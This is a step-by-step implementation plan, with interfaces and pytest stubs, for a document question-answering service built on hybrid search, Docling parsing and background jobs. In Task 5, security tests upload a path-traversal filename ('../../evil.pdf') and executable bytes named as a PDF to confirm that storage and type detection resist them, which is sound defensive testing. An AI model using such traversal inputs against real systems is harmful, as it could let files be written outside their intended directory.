# Document question answering: implementation plan

> **For agentic workers:** REQUIRED SUB-SKILL: Use superpowers:subagent-driven-development (recommended) or superpowers:executing-plans to implement this plan task-by-task. Steps use checkbox (`- [ ]`) syntax for tracking.

**Goal:** Let users upload documents to the research assistant and get answers that cite the page or table they came from, using hybrid search, with measured results.

**Architecture:** A Streamlit screen calls a FastAPI service that runs a LangGraph agent. A background worker reads uploads with Docling, splits them by structure and indexes them. Postgres is the source of truth, Qdrant is a rebuildable search index, and Python runs in a container with no network.

**Tech stack:** Python 3.12, uv, FastAPI, SQLAlchemy 2.1, Alembic, psycopg 3, Qdrant 1.20, FastEmbed, Docling, LangGraph 1.3, langchain-groq, langchain-ollama, Streamlit, pytest, ruff, mypy, Docker Compose, GitHub Actions.

**Spec:** `docs/superpowers/specs/2026-12-20-document-rag-design.md`

## Global constraints

- Python 3.12. Qdrant server 1.20.4 (minimum 1.20). Postgres 17.
- Every Python package goes in a virtual environment named `venv` in the project root, never in the system Python. uv would otherwise create `.venv`, so set `UV_PROJECT_ENVIRONMENT=venv` before any `uv` command: `. .\scripts\env.ps1` in PowerShell, `export UV_PROJECT_ENVIRONMENT=venv` in bash, and `env:` in CI. A `.venv` folder appearing means a command ran without it.
- The app must work without a GPU or a paid key. Chat needs a free Groq key or Ollama.
- Default models: `openai/gpt-oss-120b` (Groq), `qwen3:8b` (Ollama), `BAAI/bge-small-en-v1.5` (embedding), `Xenova/ms-marco-MiniLM-L-6-v2` (reranking).
- Limits, all configurable: 50 MB per file, 1,000 pages per file, 200 documents per user.
- Search defaults: 50 meaning + 50 keyword candidates, RRF `k = 60`, rerank the top 20, keep 6.
- Chunks target 350 tokens, with a 50-token overlap only inside a passage that has to be cut.
- The agent makes at most 6 tool calls per question and rewords a search at most twice.
- Model-written Python never runs outside the sandbox container.
- No code is copied from the reference repo.
- Every README claim must be true of the code on the same commit. Scores come only from committed result files.
- User-facing text uses plain words and says what to do next.
- **Ask the owner before downloading anything, before the first push to GitHub (the repo is public), and before adding keys.** Keys go in `.env`, entered by the owner.
- The code is synchronous throughout (SQLAlchemy sessions, Qdrant client, FastAPI `def` routes).
- Commit at the end of every task, with the message given. Run `uv run ruff check . && uv run ruff format --check . && uv run mypy src` first.

## Review focus

Inputs the spec implies but doesn't spell out, most likely first. Each has a test in the task named.

1. **A follow-up such as "and the large model?"** The search must use the earlier question's context (Task 13).
2. **A question asked while the only document is still processing.** The user is told it isn't ready yet, not that the documents don't cover it (Task 13).
3. **Deleting a document while the worker is processing it.** It must not come back or leave vectors behind (Task 8).
4. **Two different files with the same name.** Both are kept, and citations can tell them apart (Task 5).
5. **A table with no header row, or with one enormous cell.** Nothing is lost and nothing crashes (Task 10).

## File structure

```
pyproject.toml  uv.lock  .env.example  .gitignore  LICENSE  compose.yaml  alembic.ini
docker/            api.Dockerfile  worker.Dockerfile  ui.Dockerfile  sandbox.Dockerfile
scripts/           dev_services.ps1        start and stop Postgres and Qdrant on Windows
src/research_assistant/
  config.py        Settings, from environment variables
  errors.py        UserFacingError and the fixed messages
  db/              models.py  session.py  migrations/
  auth/            passwords.py  tokens.py
  documents/       detect.py (file type)  storage.py (files on disk)  service.py
  parsing/         model.py  plain_reader.py  docling_reader.py  reader.py (choice, fallback)
  chunking/        model.py  fixed.py  structural.py
  search/          embedder.py  reranker.py  index.py (Qdrant)  fusion.py  service.py
  jobs/            queue.py  handlers.py  worker.py
  agent/           llm.py  prompts.py  web.py  citations.py  sanitize.py  graph.py  events.py
  summaries/       service.py
  sandbox/         client.py
  api/             app.py  deps.py  schemas.py  routes/{auth,documents,search,chats,health}.py
  seed.py  cli.py
ui/                app.py  api_client.py  render.py
sandbox/           server.py  runner.py    (standard library only; not part of the package)
demo/              two openly licensed papers, their parsed JSON, and LICENSES.md
benchmarks/        metrics.py  beir.py  run_search.py  run_answers.py  questions/  results/
tests/             conftest.py  unit/  integration/  security/  smoke/
docs/decisions/    one short record per decision
.github/workflows/ci.yml
```

`app.py` in the root is deleted in Task 6, once the new screen replaces it.

---

## Part 1: a thin version that works end to end

### Task 1: Project setup

**Files:** Create `pyproject.toml`, `.python-version`, `.gitignore`, `.env.example`, `LICENSE` (MIT), `src/research_assistant/{__init__,config,errors}.py`, `scripts/env.ps1`, `scripts/dev_services.ps1`, `.github/workflows/ci.yml`. Test: `tests/unit/test_config.py`.

**Interfaces — produces:**
- `Settings` (pydantic-settings) and `get_settings() -> Settings` (cached). Fields: `database_url`, `qdrant_url`, `files_dir: Path`, `jwt_secret: SecretStr | None`, `groq_api_key: SecretStr | None`, `tavily_api_key: SecretStr | None`, `llm_provider: Literal["auto","groq","ollama","scripted"]`, `groq_model`, `ollama_model`, `ollama_base_url`, `embed_model`, `rerank_model`, `chunker: Literal["structural-v1","fixed-v1"]`, `sandbox_socket: Path | None`, `max_file_mb = 50`, `max_pages = 1000`, `max_documents = 200`, `evidence_threshold: float = 0.0`, `demo_accounts: bool = True`, `app_env: Literal["local","test"]`
- `Settings.resolved_provider() -> Literal["groq","ollama","scripted"]`
- `class UserFacingError(Exception)` with `message: str`, `status: int = 400`, `retry_after: int | None = None`

- [ ] **Step 1: Get the owner's permission for downloads.** List them in one message and wait for a yes: uv 0.14.0 (15.8 MB, github.com/astral-sh/uv), Python 3.12 (through uv), Qdrant 1.20.4 for Windows (32.5 MB, github.com/qdrant/qdrant), Postgres 17.7 binaries (331 MB, get.enterprisedb.com), Python packages from PyPI (PyTorch is the largest), and models from Hugging Face (about 67 + 80 + 172 + 213 MB).
- [ ] **Step 2: Create the package.** Extras keep each service small: `api` (FastAPI, FastEmbed, LangGraph, Groq, Ollama, Tavily), `worker` (Docling, FastEmbed, the CPU build of PyTorch, langchain-groq, langchain-ollama), `ui` (Streamlit, httpx, httpx-sse), `bench`. A `dev` group has pytest, ruff and mypy. Commit `uv.lock`. `.gitignore` covers `venv/`, `.venv/`, `.local/` and `.env`.
  - `scripts/env.ps1` is dot-sourced. It sets `UV_PROJECT_ENVIRONMENT=venv`, `UV_PYTHON_INSTALL_DIR` to `.local/python`, and `UV_PYTHON_INSTALL_REGISTRY` and `UV_PYTHON_INSTALL_BIN` to `0`, so Python 3.12 stays inside the project and other projects don't see it.
  - Save the output of the existing Python 3.10's `pip freeze` before installing and compare it afterwards. Expected: `venv/pyvenv.cfg` exists and names Python 3.12, there is no `.venv`, and the 3.10 package list hasn't changed.
- [ ] **Step 3: Write the failing tests**

```python
def test_auto_provider_uses_groq_when_key_present():
    assert Settings(groq_api_key="k", llm_provider="auto").resolved_provider() == "groq"

def test_auto_provider_falls_back_to_ollama():
    assert Settings(groq_api_key=None, llm_provider="auto").resolved_provider() == "ollama"

def test_scripted_provider_is_refused_outside_tests():
    with pytest.raises(ValidationError):
        Settings(llm_provider="scripted", app_env="local")

def test_secrets_never_appear_in_repr():
    assert "k-123" not in repr(Settings(groq_api_key="k-123"))
```

- [ ] **Step 4: Run** `uv run pytest tests/unit/test_config.py -v`. Expected: FAIL (module not found).
- [ ] **Step 5: Implement** `config.py` and `errors.py`. `Settings` must not read `.env` during tests.
- [ ] **Step 6: Run again.** Expected: 4 passed.
- [ ] **Step 7: Write `scripts/dev_services.ps1`** with `start`, `stop` and `status`. It runs Postgres (port 5433) and Qdrant (port 6333) from `.local/`, which is ignored by git, and stops only the processes it started. Run `start`, then `status`. Expected: both report `running`.
- [ ] **Step 8: Write `ci.yml`** with a `checks` job (ruff, mypy, unit tests) and an `integration` job that has `postgres:17` and `qdrant/qdrant:v1.20.4` service containers.
- [ ] **Step 9: Commit** `chore: set up project, settings and checks`

### Task 2: Database

**Files:** Create `db/models.py`, `db/session.py`, `db/migrations/`, `alembic.ini`, `tests/conftest.py`. Test: `tests/integration/test_models.py`.

**Interfaces — produces:**
- `session_scope() -> ContextManager[Session]`
- Tables below. IDs are UUIDs. Every timestamp is UTC.

| Table | Columns beyond `id` and `created_at` |
|---|---|
| `users` | `email` (lowercase, unique), `password_hash`, `is_demo` |
| `documents` | `user_id`, `filename`, `content_hash`, `media_type`, `size_bytes`, `status`, `progress`, `error`, `note`, `page_count`, `parsed` (JSONB), `reader`; unique (`user_id`, `content_hash`) |
| `chunks` | `document_id` (cascade), `user_id`, `chunker`, `ordinal`, `kind`, `display_text`, `search_text`, `page_start`, `page_end`, `section`, `label`, `table_index`, `part_index`, `token_count`; unique (`document_id`, `chunker`, `ordinal`) |
| `jobs` | `kind` (`process`, `delete`, `summarize`), `document_id` (no foreign key, so a delete job outlives its document), `payload`, `status`, `attempts`, `run_after`, `lease_until`, `error` |
| `summaries` | `document_id` (cascade), `model`, `status`, `progress`, `text`, `citations` (JSONB), `error`; unique (`document_id`, `model`) |
| `chats` | `user_id`, `title`, `web_enabled` (default true) |
| `messages` | `chat_id` (cascade), `role`, `content`, `status` (`done`, `pending`, `interrupted`, `failed`), `label`, `timings` (JSONB), `summary_id` |
| `citations` | `message_id` (cascade), `marker`, `document_id` (set null), `filename`, `page_start`, `page_end`, `section`, `label`, `excerpt`, `kind`, `url`, `ranks` (JSONB) |
| `message_images` | `message_id` (cascade), `png` |

- `DocumentStatus`: `queued`, `processing`, `ready`, `failed`, `deleting`
- Fixtures: `db` (a clean schema per test) and `make_user(email="a@example.com") -> User`. If the services aren't running, integration tests skip locally with a message and fail when `CI=true`.

- [ ] **Step 1: Write the failing tests**

```python
def test_same_file_cannot_be_stored_twice_for_one_user(db, make_user): ...      # IntegrityError
def test_same_file_is_allowed_for_two_users(db, make_user): ...
def test_deleting_a_document_keeps_its_citations(db, make_user):
    ...  # citation row survives with document_id None
def test_migrations_match_models(db):
    assert compare_metadata(MigrationContext.configure(db.connection()), Base.metadata) == []
```

- [ ] **Step 2: Run** `uv run pytest tests/integration/test_models.py -v`. Expected: FAIL.
- [ ] **Step 3: Implement** the models and one initial migration.
- [ ] **Step 4: Run again.** Expected: 4 passed.
- [ ] **Step 5: Commit** `feat: add database schema`

### Task 3: Document model, plain reader and fixed-size chunker

This is the simple path. It gets the thin version working, and later serves as the fallback reader and the comparison in the answer-quality test.

**Files:** Create `parsing/{model,plain_reader}.py`, `chunking/{model,fixed}.py`. Test: `tests/unit/test_plain_path.py`.

**Interfaces — produces:**

```python
@dataclass(frozen=True)
class TableData:
    header: list[str] | None
    rows: list[list[str]]
    caption: str | None

@dataclass(frozen=True)
class Block:
    kind: Literal["heading", "paragraph", "list_item", "code", "table"]
    text: str                      # "" for tables
    page: int | None               # starts at 1; None when the format has no pages
    level: int | None = None       # headings only
    table: TableData | None = None

@dataclass(frozen=True)
class ParsedDocument:
    title: str
    blocks: list[Block]
    page_count: int | None
    reader: Literal["docling", "plain"]
    # to_json() -> dict, from_json(dict) -> ParsedDocument

@dataclass(frozen=True)
class Chunk:
    ordinal: int
    kind: Literal["text", "table"]
    display_text: str              # what the language model reads
    search_text: str               # what gets embedded and keyword-indexed
    page_start: int | None
    page_end: int | None
    section: str | None
    label: str | None              # "Table 3"
    table_index: int | None
    part_index: int | None
    token_count: int

CountTokens = Callable[[str], int]
def read_plain(path: Path, title: str) -> ParsedDocument          # PDF via pypdfium2, else UTF-8 text
def chunk_fixed(doc: ParsedDocument, count: CountTokens, size: int = 350, overlap: int = 50) -> list[Chunk]
```

- [ ] **Step 1: Write the failing tests.** Build small PDFs in a fixture with matplotlib's PDF backend.

```python
def test_plain_reader_keeps_page_numbers(two_page_pdf):
    assert [b.page for b in read_plain(two_page_pdf, "t").blocks] == [1, 2]

def test_parsed_document_round_trips_through_json(parsed_with_table):
    assert ParsedDocument.from_json(json.loads(json.dumps(parsed_with_table.to_json()))) == parsed_with_table

def test_fixed_chunks_cover_all_text_within_size(long_doc, count):
    chunks = chunk_fixed(long_doc, count)
    assert all(c.token_count <= 350 for c in chunks)
    assert set(long_doc.blocks[0].text.split()) <= set(" ".join(c.display_text for c in chunks).split())

def test_chunk_spanning_pages_records_both(two_page_doc, count):
    assert (chunk_fixed(two_page_doc, count)[0].page_start, chunk_fixed(two_page_doc, count)[0].page_end) == (1, 2)
```

- [ ] **Step 2: Run** `uv run pytest tests/unit/test_plain_path.py -v`. Expected: FAIL.
- [ ] **Step 3: Implement** the four files. `chunk_fixed` ignores structure on purpose.
- [ ] **Step 4: Run again.** Expected: 4 passed.
- [ ] **Step 5: Commit** `feat: add document model and plain reader`

### Task 4: Embedding and the Qdrant index

**Files:** Create `search/{embedder,index}.py`. Test: `tests/integration/test_index.py`.

**Interfaces — produces:**

```python
class Embedder:
    def embed_passages(self, texts: list[str]) -> list[list[float]]
    def embed_query(self, text: str) -> list[float]
    def count_tokens(self, text: str) -> int
    dimension: int                                                 # 384 for the default model

def chunk_id(document_id: UUID, chunker: str, ordinal: int) -> UUID   # uuid5; also the Qdrant point ID
def indexed_text(title: str, chunk: Chunk) -> str                     # title, section, search_text on separate lines

class ChunkIndex:
    def __init__(self, client: QdrantClient, embedder: Embedder, chunker: str)
    collection: str                                                # "chunks__bge-small-en-v1-5__structural-v1"
    def ensure(self) -> None
    def add(self, *, user_id: UUID, document_id: UUID, title: str, chunks: list[Chunk]) -> None
    def remove_document(self, document_id: UUID) -> None
    def meaning(self, user_id: UUID, query: str, limit: int, document_ids: list[UUID] | None) -> list[UUID]
    def keyword(self, user_id: UUID, query: str, limit: int, document_ids: list[UUID] | None) -> list[UUID]
```

Decisions the code must follow:
- `embed_query` adds BGE's query instruction, `"Represent this sentence for searching relevant passages: "`. Passages get no prefix.
- The point payload is `user_id`, `document_id` and `keyword_text` (the output of `indexed_text`). `user_id` is a keyword index with `is_tenant=True`, and `document_id` is a keyword index.
- `keyword_text` has a text index: word tokenizer, lowercase, English stopwords, English Snowball stemmer, BM25 scoring.
- `keyword` uses `models.TextQuery` with `using="keyword_text"` and `SearchParams(idf=IdfCorpusParams(corpus=<user filter>))`.
- `ensure` creates any missing index on an existing collection, so it's safe to call on every start.

- [ ] **Step 1: Write the failing tests**

```python
def test_meaning_search_finds_paraphrase(index, alice): ...        # "automobile" finds the "car" chunk
def test_keyword_search_finds_exact_code(index, alice): ...        # "QX-4417" ranks first
def test_keyword_search_matches_word_forms(index, alice): ...      # "training" finds "trained"
def test_searches_never_return_another_users_chunks(index, alice, bob): ...
def test_other_users_files_do_not_change_keyword_order(index, alice, bob):
    before = index.keyword(alice, "rare common", 10, None)
    index.add(user_id=bob, document_id=uuid4(), title="b", chunks=many_chunks_containing("rare"))
    assert index.keyword(alice, "rare common", 10, None) == before
def test_adding_twice_does_not_duplicate(index, alice): ...
def test_query_prefix_is_applied_only_to_queries(embedder):
    assert embedder.embed_query("x") != embedder.embed_passages(["x"])[0]
```

- [ ] **Step 2: Run** `uv run pytest tests/integration/test_index.py -v`. Expected: FAIL.
- [ ] **Step 3: Implement** both files.
- [ ] **Step 4: Run again.** Expected: 7 passed.
- [ ] **Step 5: Commit** `feat: add embedding and search index`

### Task 5: Upload and ask through the API

**Files:** Create `documents/{detect,storage,service}.py`, `agent/{llm,prompts,citations}.py`, `search/service.py`, `api/{app,deps,schemas}.py`, `api/routes/{documents,chats,health}.py`. Test: `tests/unit/test_citations.py`, `tests/integration/test_thin_path.py`.

**Interfaces — produces:**

```python
def detect_type(data: bytes, filename: str) -> str                 # "pdf" | "docx" | "md" | "txt"; UserFacingError otherwise
class FileStore:  # save(document_id, data) -> Path; path(document_id) -> Path; delete(document_id) -> None

class DocumentService:
    def create(self, user_id: UUID, filename: str, data: bytes) -> Document
    def list(self, user_id: UUID) -> list[Document]
    def get(self, user_id: UUID, document_id: UUID) -> Document     # 404 if it isn't this user's

@dataclass(frozen=True)
class StageRanks: meaning: int | None; keyword: int | None; fused: int | None; final: int
@dataclass(frozen=True)
class SearchHit:
    chunk_id: UUID; document_id: UUID; filename: str; text: str; kind: str
    page_start: int | None; page_end: int | None; section: str | None; label: str | None
    table_index: int | None; ranks: StageRanks; score: float | None
@dataclass(frozen=True)
class SearchResult: hits: list[SearchHit]; timings_ms: dict[str, int]
SearchMode = Literal["keyword", "meaning", "hybrid", "hybrid_rerank"]
class SearchService:
    def search(self, user_id: UUID, query: str, *, document_ids: list[UUID] | None = None,
               mode: SearchMode = "hybrid_rerank", limit: int = 6) -> SearchResult

@dataclass(frozen=True)
class CheckedAnswer: text: str; used: list[int]
def check_citations(text: str, valid: set[int]) -> CheckedAnswer
def make_llm(settings: Settings) -> BaseChatModel | None            # None when nothing is configured
def current_user() -> User                                          # dependency; a fixed local user until Task 7
```

- `ScriptedLLM(responses)` lives in `agent/llm.py` and works only when `app_env="test"`. It records every prompt in `.calls`, and the smoke test uses it inside Docker.
- For now `POST /documents` processes inline with the plain reader and the fixed chunker, `SearchService` supports `mode="meaning"` only (callers pass it explicitly until Task 11), and `POST /chats/{id}/messages` returns plain JSON. Tasks 8, 11 and 14 replace these.
- Groq runs with low reasoning effort, and Ollama with `reasoning=False`.

- [ ] **Step 1: Write the failing tests**

```python
def test_invalid_markers_are_removed():
    assert check_citations("Rate is 0.1 [1]. Also [7].", {1, 2}) == CheckedAnswer("Rate is 0.1 [1]. Also.", [1])
def test_grouped_markers_are_split_and_checked():
    assert check_citations("Yes [1, 9].", {1}).text == "Yes [1]."

def test_type_comes_from_content_not_name():
    assert detect_type(PDF_BYTES, "notes.txt") == "pdf"
    with pytest.raises(UserFacingError): detect_type(EXE_BYTES, "paper.pdf")
def test_stored_path_ignores_user_filename(client, files_dir):
    upload(client, "../../evil.pdf", PDF_BYTES)
    assert all(p.resolve().is_relative_to(files_dir) for p in files_dir.rglob("*"))
def test_same_upload_returns_existing_document(client): ...        # same ID, one row
def test_same_name_different_content_gets_a_distinct_name(client):
    assert [upload(client, "report.txt", b"one")["filename"], upload(client, "report.txt", b"two")["filename"]] \
        == ["report.txt", "report (2).txt"]
def test_limits_have_clear_messages(client): ...                   # 51 MB, then the 201st document
def test_upload_then_ask_returns_cited_answer(client, scripted_llm):
    doc = upload(client, "paper.pdf", TWO_PAGE_PDF)
    body = ask(client, "What dropout rate was used?")
    assert body["citations"][0] | {"document_id": doc["id"], "page_start": 2} == body["citations"][0]
def test_no_model_configured_explains_what_to_do(client_without_llm): ...   # mentions GROQ_API_KEY and Ollama
def test_health_ready_reports_each_dependency(client): ...
```

- [ ] **Step 2: Run** both test files. Expected: FAIL.
- [ ] **Step 3: Implement.** `SearchService` loads chunk text from Postgres with `user_id` and `status = 'ready'` in the query, and drops anything that doesn't match.
- [ ] **Step 4: Run again.** Expected: all pass.
- [ ] **Step 5: Commit** `feat: upload a document and ask about it`

### Task 6: Basic screen and Docker

**Files:** Create `ui/{app,api_client}.py`, `docker/{api,ui}.Dockerfile`, `compose.yaml`, `.dockerignore`, `tests/smoke/test_compose.py`. Modify `ci.yml`, `README.md`. Delete `app.py`.

**Interfaces — produces:** `ApiClient(base_url, token=None)` with `upload`, `documents`, `ask`. Compose services: `ui` (8501), `api` (8000), `postgres`, `qdrant`, and a `migrate` step that runs Alembic first. Task 8 adds `worker`, and Task 16 adds `sandbox`.

- [ ] **Step 1: Write the failing smoke test.** It waits for `/health/ready`, uploads a two-page PDF, asks a question with the scripted model, and asserts a citation on page 2. Run it with `uv run pytest tests/smoke --compose`.
- [ ] **Step 2: Write the images.** Each has several build stages, a non-root user and only its own extra. Embedding and reranking models are baked in, so the first start doesn't wait on downloads. Only `ui` and `api` publish ports, bound to `127.0.0.1`.
- [ ] **Step 3: Write the compose file.** It must start with no `.env` at all. `extra_hosts` maps `host.docker.internal`, so a host Ollama is reachable on Linux too. The `local-llm` profile adds an Ollama container and pulls the model.
- [ ] **Step 4: Build the screen** with upload, a document list, and a chat that shows citations.
- [ ] **Step 5: Run it on Windows** with `scripts/dev_services.ps1 start`, the API and the UI. Upload a file and ask a question in the browser. Expected: a cited answer.
- [ ] **Step 6: Replace the README** with a short, true one: what works now, how to start it, what's coming. Remove the memory claim and the missing screenshots.
- [ ] **Step 7: Ask the owner before the first push.** Then push `feature/document-rag` and check that CI passes, including a new `smoke` job that runs Step 1.
- [ ] **Step 8: Commit** `feat: add basic screen and Docker setup`

---

## Part 2: accounts

### Task 7: Accounts and user separation

**Files:** Create `auth/{passwords,tokens}.py`, `api/routes/auth.py`. Modify `api/deps.py`, `ui/{app,api_client}.py`. Test: `tests/integration/test_accounts.py`, `tests/security/test_separation.py`.

**Interfaces — produces:**
- `hash_password(str) -> str` and `verify_password(str, hash) -> bool` (Argon2id)
- `issue_token(user_id: UUID) -> str` and `read_token(str) -> UUID` (HS256, 60 minutes)
- `current_user(token) -> User` replaces the fixed user. If `jwt_secret` is unset, the API makes a random one at startup.

- [ ] **Step 1: Write the failing tests**

```python
def test_register_then_login(client): ...
def test_wrong_password_and_unknown_email_look_the_same(client): ...    # same status, same body
def test_email_is_case_insensitive(client): ...
def test_short_password_is_refused(client): ...                         # under 10 characters
def test_expired_and_altered_tokens_are_refused(client): ...            # 401

@pytest.mark.parametrize("route", all_routes_with_an_id(app))
def test_other_users_ids_return_404(route, client, alice, bob): ...
def test_every_route_needs_sign_in_except_listed(app):
    assert public_routes(app) == {"/auth/register", "/auth/login", "/health/live", "/health/ready"}
def test_search_hit_for_wrong_user_is_dropped(db, index, alice, bob): ...   # Qdrant payload altered on purpose
```

`all_routes_with_an_id` reads the app's routes, so any route added later is covered automatically.

- [ ] **Step 2: Run** both files. Expected: FAIL.
- [ ] **Step 3: Implement,** and add sign-in, registration and sign-out to the screen. The token stays in Streamlit's session state.
- [ ] **Step 4: Run again.** Expected: all pass.
- [ ] **Step 5: Commit** `feat: add accounts and keep users separate`

---

## Part 3: document processing

### Task 8: Background jobs

**Files:** Create `jobs/{queue,handlers,worker}.py`, `docker/worker.Dockerfile`. Modify `documents/service.py`, `api/routes/documents.py`, `compose.yaml`. Test: `tests/integration/test_jobs.py`.

**Interfaces — produces:**

```python
def enqueue(session: Session, kind: JobKind, document_id: UUID, payload: dict | None = None) -> Job
def claim(session: Session, lease_seconds: int = 300) -> Job | None      # FOR UPDATE SKIP LOCKED
def heartbeat(session: Session, job: Job) -> None                        # every 60 s, from a side thread
def fail(session: Session, job: Job, message: str, *, permanent: bool) -> None
class PermanentError(Exception)                                          # its text is shown to the user
def run_worker(stop: threading.Event) -> None
DocumentService.retry(user_id, document_id) -> Document
DocumentService.delete(user_id, document_id) -> None
```

- Jobs get three attempts, waiting 30 and then 120 seconds. Other errors show "Something went wrong while reading this file. You can try again."
- `process` writes chunks and vectors, then sets `ready` only if the document is still `processing`. Otherwise it removes what it wrote.
- `delete` removes vectors, then the file, then the row, and blanks `excerpt` on its citations. Every step can safely run twice.
- Processing a failed document again, by retry or by re-uploading it, resets its attempts.

- [ ] **Step 1: Write the failing tests**

```python
def test_document_and_job_are_created_together(db): ...           # enqueue failure leaves no document row
def test_two_workers_never_claim_the_same_job(db): ...
def test_job_from_dead_worker_is_picked_up_after_lease(db, frozen_time): ...
def test_third_failure_marks_document_failed_with_message(db): ...
def test_permanent_error_is_not_retried(db): ...                  # attempts == 1
def test_rerunning_a_half_finished_job_leaves_no_duplicates(db, index): ...
def test_document_is_not_searchable_until_ready(client): ...
def test_delete_during_processing_leaves_nothing_behind(db, index, files):
    ...  # delete between embedding and the final status change: no row, no vectors, no file
def test_deleted_document_citation_loses_its_excerpt(client): ...
def test_reupload_of_failed_document_starts_again(client): ...
def test_qdrant_down_retries_then_recovers(db, flaky_qdrant): ...
```

- [ ] **Step 2: Run** `uv run pytest tests/integration/test_jobs.py -v`. Expected: FAIL.
- [ ] **Step 3: Implement.** `POST /documents` now returns `202` straight away. Add `POST /documents/{id}/retry` and `DELETE /documents/{id}`.
- [ ] **Step 4: Run again.** Expected: all pass. Add the `worker` service to Compose and run the smoke test too, since the worker now does the processing.
- [ ] **Step 5: Commit** `feat: process uploads in the background`

### Task 9: Reading documents with Docling

**Files:** Create `parsing/{docling_reader,reader}.py`. Modify `jobs/handlers.py`, `docker/worker.Dockerfile` (bake in Docling's models). Test: `tests/integration/test_readers.py`, `tests/fixtures/documents/`.

**Interfaces — produces:**

```python
def read_docling(path: Path, title: str, media_type: str, on_progress: Callable[[int], None]) -> ParsedDocument
def read_document(path: Path, title: str, media_type: str, *, max_pages: int,
                  on_progress: Callable[[int], None]) -> tuple[ParsedDocument, str | None]   # note for the user
```

- Docling options: `do_ocr=False`, `do_table_structure=True`, accurate table mode. Images, page headers and page footers are dropped. `docling` and `torch` are imported only inside `docling_reader.py`.
- PDFs are read 20 pages at a time, which keeps memory steady and gives real progress.
- Reading runs in a separate process, limited to `120 + 3 × pages` seconds. If Docling fails, crashes or runs out of time on a PDF, the plain reader takes over with the note "Tables may be incomplete."
- A PDF counts as scanned when it averages under 20 characters a page.

| Case | Message (`PermanentError`) |
|---|---|
| Scanned | This PDF is scanned, so it has no readable text. |
| Password-protected | This PDF is password-protected. Remove the password and upload it again. |
| Damaged | This file is damaged and can't be opened. |
| Empty | This file has no text. |
| Too long | This file has more than 1,000 pages. Split it and upload the parts. |

- [ ] **Step 1: Make the test documents** with a script that's committed too: a PDF with a ruled table, a borderless table and two headings, the same content as Word and Markdown, plus one file for each case above.
- [ ] **Step 2: Write the failing tests**

```python
@pytest.mark.parametrize("name", ["tables.pdf", "tables.docx", "tables.md"])
def test_tables_match_cell_by_cell(name):
    doc, note = read(name)
    assert [t.table for t in doc.blocks if t.kind == "table"][0] == EXPECTED_TABLE and note is None
def test_borderless_table_is_found(): ...
def test_headings_and_page_numbers_are_kept(): ...
@pytest.mark.parametrize(("name", "message"), BAD_FILES)
def test_bad_files_fail_with_clear_message(name, message): ...
def test_docling_crash_falls_back_to_plain_reader(monkeypatch): ...     # note == "Tables may be incomplete."
def test_progress_increases_to_100(): ...
```

- [ ] **Step 3: Run** `uv run pytest tests/integration/test_readers.py -v`. Expected: FAIL.
- [ ] **Step 4: Implement** both files.
- [ ] **Step 5: Run again.** Expected: all pass.
- [ ] **Step 6: Commit** `feat: read documents and tables with Docling`

### Task 10: Structural chunking

**Files:** Create `chunking/structural.py`. Modify `jobs/handlers.py`, `search/service.py`, `cli.py`. Test: `tests/unit/test_structural.py`, `tests/integration/test_reindex.py`.

**Interfaces — produces:**

```python
def chunk_structural(doc: ParsedDocument, count: CountTokens, target: int = 350, overlap: int = 50) -> list[Chunk]
def table_markdown(table: TableData, rows: slice | None = None) -> str
def table_search_text(table: TableData, rows: slice | None = None) -> str   # "Model: base; Dropout: 0.1"
SearchService.expand_table(user_id: UUID, hit: SearchHit, max_tokens: int = 1500) -> SearchHit
# cli: `research-assistant reindex`
```

The rules, in order:
1. A heading closes the current chunk. `section` is the heading path, such as "3 Experiments > 3.2 Results".
2. Paragraphs and list items are added until the next one would pass the target.
3. A single block over the target is cut between sentences, and only those pieces overlap.
4. A table closes the current chunk and starts its own. If it passes the target, it's split between rows. Every piece starts with the caption and header.
5. One row is never cut, even when it's over the target. The embedder shortens what it reads, but `display_text` keeps everything.
6. `label` is "Table 3" when the caption starts that way, otherwise "Table on page 8", or "Table in <section>" when there are no pages.
7. Files with no headings use "Paragraph 12" as the section.

- [ ] **Step 1: Write the failing tests**

```python
def test_small_table_is_one_chunk_with_caption_and_section(count): ...
def test_large_table_pieces_repeat_caption_and_header(count):
    pieces = [c for c in chunk_structural(doc_with_table(rows=200), count) if c.kind == "table"]
    assert len(pieces) > 1
    assert all(p.display_text.startswith("Table 3: Results by model\n\n| Model | Dropout | Score |") for p in pieces)
def test_every_row_appears_exactly_once(count): ...
def test_search_text_pairs_values_with_columns():
    assert table_search_text(T) == "Model: base; Dropout: 0.1; Score: 25.8\nModel: large; Dropout: 0.3; Score: 26.4"
def test_text_and_table_never_share_a_chunk(count): ...
def test_heading_starts_a_new_chunk(count): ...
def test_overlap_only_inside_a_cut_passage(count): ...
def test_table_without_header_keeps_all_values(count): ...
def test_one_huge_cell_does_not_crash_or_lose_text(count): ...
def test_expand_table_returns_whole_table_when_small(db): ...
def test_expand_table_keeps_the_piece_when_table_is_large(db): ...
def test_reindex_builds_new_collection_then_switches(db, index): ...    # old results are served until the switch
```

- [ ] **Step 2: Run** both files. Expected: FAIL.
- [ ] **Step 3: Implement,** and make `structural-v1` the default. `reindex` works from `documents.parsed`.
- [ ] **Step 4: Run again.** Expected: all pass.
- [ ] **Step 5: Commit** `feat: split documents by structure and keep tables whole`

---

## Part 4: search

### Task 11: Hybrid search with reranking

**Files:** Create `search/{fusion,reranker}.py`, `api/routes/search.py`. Modify `search/service.py`. Test: `tests/unit/test_fusion.py`, `tests/integration/test_search.py`.

**Interfaces — produces:**

```python
def fuse(rankings: list[list[UUID]], k: int = 60) -> list[tuple[UUID, float]]   # sum of 1 / (k + rank), rank from 1
class Reranker:
    def score(self, query: str, texts: list[str]) -> list[float]
```

`SearchService.search` now supports every `SearchMode` and fills in `StageRanks`. The app does the fusion because Qdrant's own fusion doesn't return the position in each list. The reranker reads what the searches read, `indexed_text`: title, section and `search_text`. Its order is one vote beside the two searches, not the last word: in `hybrid_rerank` the hits are ordered by `1/(10 + meaning place) + 1/(10 + keyword place) + 1/(10 + reranked place)`, `StageRanks` carries `reranked`, and `score` stays the model's own number.

- [ ] **Step 1: Write the failing tests**

```python
def test_fuse_matches_hand_calculation():
    a, b, c = ids(3)
    assert fuse([[a, b], [b, c]]) == [(b, pytest.approx(1/62 + 1/61)), (a, pytest.approx(1/61)), (c, pytest.approx(1/62))]
def test_fuse_breaks_ties_the_same_way_every_time(): ...
def test_hybrid_finds_what_each_search_alone_misses(search, alice): ...   # one paraphrase, one exact code
def test_ranks_are_reported_for_each_stage(search, alice): ...
def test_selected_documents_limit_results(search, alice): ...
def test_selecting_another_users_document_returns_404(client, alice, bob): ...
def test_empty_library_returns_no_hits(search, alice): ...
def test_search_route_reports_scores_and_timings(client, alice): ...
```

